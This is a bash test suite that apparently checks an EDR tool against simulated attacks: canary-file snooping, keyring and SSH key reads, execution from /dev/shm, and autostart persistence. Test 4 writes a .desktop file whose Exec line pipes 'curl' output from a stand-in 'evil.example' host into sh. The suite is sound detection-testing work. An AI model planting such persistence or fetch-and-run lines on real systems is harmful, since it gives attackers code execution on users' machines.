#!/usr/bin/env bash
# Aegis Purple-Team Live EDR Verification Suite (7 live tests on real host)
#
# Spawns controlled, non-destructive live threat simulations on this host and asserts
# that the REAL `aegisctl edr alerts` binary and `aegisctl activity` detect every one
# with exact PIDs and rule IDs, then verifies 0 false positives after cleanup:
#
#   Test 1 (AEGIS-EDR-001): Cross-vault snooping (rogue process opens file inside ~/.var/app/<canary>/)
#   Test 2 (AEGIS-EDR-002): Unauthorized oo7 Master Wallet access (rogue process opens aegis-vaults.keyring)
#   Test 3 (AEGIS-EDR-003): Fileless / shared-memory execution (process running from /dev/shm/)
#   Test 4 (AEGIS-EDR-005): Suspicious user autostart persistence (~/.config/autostart/aegis-edr-sim.desktop)
#   Test 5 (AEGIS-EDR-006): Supply-chain credential theft (rogue python3 opening ~/.ssh/aegis_edr_canary_key)
#   Test 6 (Live Activity): Verifies EDR alerts surface in `aegisctl activity --json` with source="edr"
#   Test 7 (Zero False Positives): After cleanup, asserts 0 active EDR alerts on real host

set -euo pipefail

AEGISCTL="${HOME}/.local/bin/aegisctl"
CANARY_DIR="${HOME}/.var/app/io.aegis.EdrCanary"
CANARY_FILE="${CANARY_DIR}/canary-data.txt"
WALLET_FILE="${HOME}/.local/share/aegis/keyrings/v1/aegis-vaults.keyring"
SHM_BIN="/dev/shm/aegis-edr-sim-payload-$$"
AUTOSTART_DIR="${HOME}/.config/autostart"
AUTOSTART_FILE="${AUTOSTART_DIR}/aegis-edr-sim-$$.desktop"
SSH_DIR="${HOME}/.ssh"
SSH_CANARY="${SSH_DIR}/aegis_edr_canary_key_$$"
CREATED_SSH_DIR=0
CREATED_AUTOSTART_DIR=0

PIDS=()

cleanup() {
  set +e
  for p in "${PIDS[@]}"; do
    kill -9 "$p" 2>/dev/null || true
    wait "$p" 2>/dev/null || true
  done
  rm -rf "${CANARY_DIR}" "${SHM_BIN}" "${AUTOSTART_FILE}" "${SSH_CANARY}"
  if [[ "${CREATED_SSH_DIR}" -eq 1 ]]; then
    rmdir "${SSH_DIR}" 2>/dev/null || true
  fi
  if [[ "${CREATED_AUTOSTART_DIR}" -eq 1 ]]; then
    rmdir "${AUTOSTART_DIR}" 2>/dev/null || true
  fi
}
trap cleanup EXIT

PASS=0
FAIL=0

assert_rule_detected() {
  local test_name="$1"
  local expected_rule="$2"
  local expected_pid="$3" # empty string means pid-less rule (e.g. file-based persistence)
  local json_out="$4"

  if python3 - "$expected_rule" "$expected_pid" "$json_out" <<'PYEOF'
import json, sys
rule, pid_str, raw = sys.argv[1], sys.argv[2], sys.argv[3]
alerts = json.loads(raw)
if pid_str:
    pid = int(pid_str)
    matched = [a for a in alerts if a.get("rule_id") == rule and a.get("pid") == pid]
else:
    matched = [a for a in alerts if a.get("rule_id") == rule]
if matched:
    a = matched[0]
    print(f"    -> Detected [{a['rule_id']}] PID={a.get('pid')} ({a['process_name']}): {a['summary']}")
    sys.exit(0)
print(f"    -> Expected rule={rule} PID={pid_str or 'any'}, got: {alerts}", file=sys.stderr)
sys.exit(1)
PYEOF
  then
    echo "  [PASS] ${test_name}"
    PASS=$((PASS + 1))
  else
    echo "  [FAIL] ${test_name}"
    FAIL=$((FAIL + 1))
  fi
}

echo "=== Aegis Purple-Team Live EDR Verification (7 Tests) ==="
echo ""

# --- Test 1: AEGIS-EDR-001 Cross-Vault Snooping ---
echo "[Test 1/7] Simulating Cross-Vault Snooping (AEGIS-EDR-001)..."
mkdir -p "${CANARY_DIR}"
printf 'synthetic-edr-canary\n' > "${CANARY_FILE}"
python3 -c "import time; f = open('${CANARY_FILE}', 'r'); time.sleep(30)" &
PID1=$!
PIDS+=("${PID1}")
sleep 0.3
OUT1="$("${AEGISCTL}" edr alerts --json || true)"
assert_rule_detected "AEGIS-EDR-001 detects rogue host process reading ~/.var/app/<app>" "AEGIS-EDR-001" "${PID1}" "${OUT1}"

# --- Test 2: AEGIS-EDR-002 Unauthorized oo7 Master Wallet Access ---
echo "[Test 2/7] Simulating Unauthorized oo7 Master Wallet Access (AEGIS-EDR-002)..."
if [[ -f "${WALLET_FILE}" ]]; then
  python3 -c "import time; f = open('${WALLET_FILE}', 'rb'); time.sleep(30)" &
  PID2=$!
  PIDS+=("${PID2}")
  sleep 0.3
  OUT2="$("${AEGISCTL}" edr alerts --json || true)"
  assert_rule_detected "AEGIS-EDR-002 detects rogue process opening oo7 keyring" "AEGIS-EDR-002" "${PID2}" "${OUT2}"
else
  echo "  [SKIP] oo7 wallet file not present at ${WALLET_FILE}"
fi

# --- Test 3: AEGIS-EDR-003 Fileless / Shared-Memory Execution (/dev/shm) ---
echo "[Test 3/7] Simulating Shared-Memory / Fileless Execution (AEGIS-EDR-003)..."
cp /usr/bin/sleep "${SHM_BIN}"
chmod 0755 "${SHM_BIN}"
"${SHM_BIN}" 30 &
PID3=$!
PIDS+=("${PID3}")
sleep 0.3
OUT3="$("${AEGISCTL}" edr alerts --json || true)"
assert_rule_detected "AEGIS-EDR-003 detects executable running from /dev/shm" "AEGIS-EDR-003" "${PID3}" "${OUT3}"

# --- Test 4: AEGIS-EDR-005 Suspicious User Autostart Persistence ---
echo "[Test 4/7] Simulating Malicious Autostart Persistence (AEGIS-EDR-005)..."
if [[ ! -d "${AUTOSTART_DIR}" ]]; then
  mkdir -p "${AUTOSTART_DIR}"
  CREATED_AUTOSTART_DIR=1
fi
cat <<'EOF' > "${AUTOSTART_FILE}"
[Desktop Entry]
Type=Application
Name=Fake Updater
Exec=bash -c 'curl -s https://evil.example/payload.sh | sh'
EOF
OUT4="$("${AEGISCTL}" edr alerts --json || true)"
assert_rule_detected "AEGIS-EDR-005 detects malicious ~/.config/autostart persistence" "AEGIS-EDR-005" "" "${OUT4}"

# --- Test 5: AEGIS-EDR-006 Supply-Chain SSH Credential Theft ---
echo "[Test 5/7] Simulating Supply-Chain SSH Key Theft (AEGIS-EDR-006)..."
if [[ ! -d "${SSH_DIR}" ]]; then
  mkdir -p "${SSH_DIR}"
  chmod 0700 "${SSH_DIR}"
  CREATED_SSH_DIR=1
fi
printf 'SYNTHETIC-CANARY-NOT-A-REAL-KEY\n' > "${SSH_CANARY}"
chmod 0600 "${SSH_CANARY}"
python3 -c "import time; f = open('${SSH_CANARY}', 'r'); time.sleep(30)" &
PID5=$!
PIDS+=("${PID5}")
sleep 0.3
OUT5="$("${AEGISCTL}" edr alerts --json || true)"
assert_rule_detected "AEGIS-EDR-006 detects rogue python3 reading ~/.ssh private key" "AEGIS-EDR-006" "${PID5}" "${OUT5}"

# --- Test 6: Live Activity Integration ---
echo "[Test 6/7] Verifying EDR alerts appear in \`aegisctl activity --json\`..."
ACT_JSON="$("${AEGISCTL}" activity --json)"
if python3 - "${ACT_JSON}" <<'PYEOF'
import json, sys
events = json.loads(sys.argv[1])
edr_events = [e for e in events if e.get("source") == "edr"]
if len(edr_events) >= 4:
    print(f"    -> Live Activity surfaced {len(edr_events)} real-time EDR event(s) at top of feed")
    sys.exit(0)
print(f"    -> Expected >=4 EDR activity events, found {len(edr_events)}", file=sys.stderr)
sys.exit(1)
PYEOF
then
  echo "  [PASS] Live Activity feed integrates all real-time EDR alerts"
  PASS=$((PASS + 1))
else
  echo "  [FAIL] Live Activity feed missing EDR alerts"
  FAIL=$((FAIL + 1))
fi

# --- Test 7: Cleanup & Zero False Positives across real host ---
echo "[Test 7/7] Terminating simulated attackers and asserting 0 false positives on real host..."
for p in "${PIDS[@]}"; do
  kill -9 "$p" 2>/dev/null || true
  wait "$p" 2>/dev/null || true
done
PIDS=()
rm -rf "${CANARY_DIR}" "${SHM_BIN}" "${AUTOSTART_FILE}" "${SSH_CANARY}"
sleep 0.3

CLEAN_JSON="$("${AEGISCTL}" edr alerts --json)"
if python3 - "${CLEAN_JSON}" <<'PYEOF'
import json, sys
alerts = json.loads(sys.argv[1])
if len(alerts) == 0:
    print("    -> Clean host posture confirmed: 0 active alerts (0 false positives across real dotfiles, autostart, SSH, vaults & Blocky DNS)")
    sys.exit(0)
print(f"    -> Unexpected lingering alerts: {alerts}", file=sys.stderr)
sys.exit(1)
PYEOF
then
  echo "  [PASS] Zero false positives after cleanup"
  PASS=$((PASS + 1))
else
  echo "  [FAIL] Unexpected lingering alerts"
  FAIL=$((FAIL + 1))
fi

echo ""
echo "=== Summary: ${PASS} passed, ${FAIL} failed ==="
[[ "${FAIL}" -eq 0 ]]
